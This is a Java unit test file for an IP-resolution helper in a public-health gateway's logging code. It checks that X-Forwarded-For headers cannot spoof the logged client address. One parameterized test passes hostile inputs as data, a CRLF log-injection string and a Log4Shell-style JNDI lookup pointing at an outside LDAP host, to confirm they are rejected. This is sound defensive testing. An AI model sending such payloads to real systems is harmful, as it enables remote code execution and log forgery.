package gov.cdc.izgateway.logging;

import jakarta.servlet.http.HttpServletRequest;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import java.util.Arrays;
import java.util.Collections;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.when;

/**
 * Tests for {@link ClientIpResolver}. Public addresses use the RFC 5737 documentation
 * ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24).
 */
class ClientIpResolverTests {
	private static final String LB = "10.1.2.3";
	private static final String CLIENT = "203.0.113.10";
	private static final String SPOOFED = "198.51.100.66";

	private static HttpServletRequest request(String remoteAddr, String... xff) {
		HttpServletRequest req = mock(HttpServletRequest.class);
		when(req.getRemoteAddr()).thenReturn(remoteAddr);
		when(req.getHeaders(ClientIpResolver.X_FORWARDED_FOR))
			.thenReturn(Collections.enumeration(Arrays.asList(xff)));
		return req;
	}

	@Test
	void usesForwardedForBehindLoadBalancer() {
		assertEquals(CLIENT, ClientIpResolver.getClientIpAddress(request(LB, CLIENT)));
	}

	@Test
	void usesRightmostEntryNotCallerSuppliedLeftmost() {
		// Caller sent "X-Forwarded-For: SPOOFED"; the ALB appended the real peer address.
		assertEquals(CLIENT, ClientIpResolver.getClientIpAddress(request(LB, SPOOFED + ", " + CLIENT)));
	}

	@Test
	void usesLastOfRepeatedHeaders() {
		assertEquals(CLIENT, ClientIpResolver.getClientIpAddress(request(LB, SPOOFED, CLIENT)));
	}

	@Test
	void ignoresTrailingBlankHeader() {
		assertEquals(CLIENT, ClientIpResolver.getClientIpAddress(request(LB, CLIENT, " ")));
	}

	@Test
	void fallsBackToRemoteAddrWithoutHeader() {
		assertEquals(LB, ClientIpResolver.getClientIpAddress(request(LB)));
	}

	@Test
	void fallsBackToRemoteAddrWhenHeadersEnumerationIsNull() {
		HttpServletRequest req = mock(HttpServletRequest.class);
		when(req.getRemoteAddr()).thenReturn(LB);
		when(req.getHeaders(ClientIpResolver.X_FORWARDED_FOR)).thenReturn(null);
		assertEquals(LB, ClientIpResolver.getClientIpAddress(req));
	}

	@Test
	void ignoresForwardedForFromUntrustedPeer() {
		// A caller connecting directly (not via our network) cannot choose its logged address.
		assertEquals(CLIENT, ClientIpResolver.getClientIpAddress(request(CLIENT, SPOOFED)));
	}

	@ParameterizedTest
	@ValueSource(strings = {
		"not-an-ip",
		"example.com",
		"203.0.113.10:443",
		"10.0.0.0/8",
		"203.0.113.10\r\nINJECTED log line",
		"203.0.113.10, ",
		"${jndi:ldap://example.com/a}"
	})
	void fallsBackToRemoteAddrWhenRightmostEntryIsNotAnIpLiteral(String xff) {
		assertEquals(LB, ClientIpResolver.getClientIpAddress(request(LB, xff)));
	}

	@Test
	void supportsIpv6Client() {
		assertEquals("2001:db8::1", ClientIpResolver.getClientIpAddress(request(LB, "2001:db8::1")));
	}

	@ParameterizedTest
	@ValueSource(strings = { "10.1.2.3", "172.16.0.1", "192.168.1.1", "127.0.0.1", "::1", "fd00::1" })
	void privateAndLoopbackPeersAreTrusted(String addr) {
		assertTrue(ClientIpResolver.isTrustedProxy(addr));
	}

	@ParameterizedTest
	@ValueSource(strings = { "203.0.113.10", "172.32.0.1", "2001:db8::1", "", "garbage" })
	void publicOrInvalidPeersAreNotTrusted(String addr) {
		assertFalse(ClientIpResolver.isTrustedProxy(addr));
	}
}
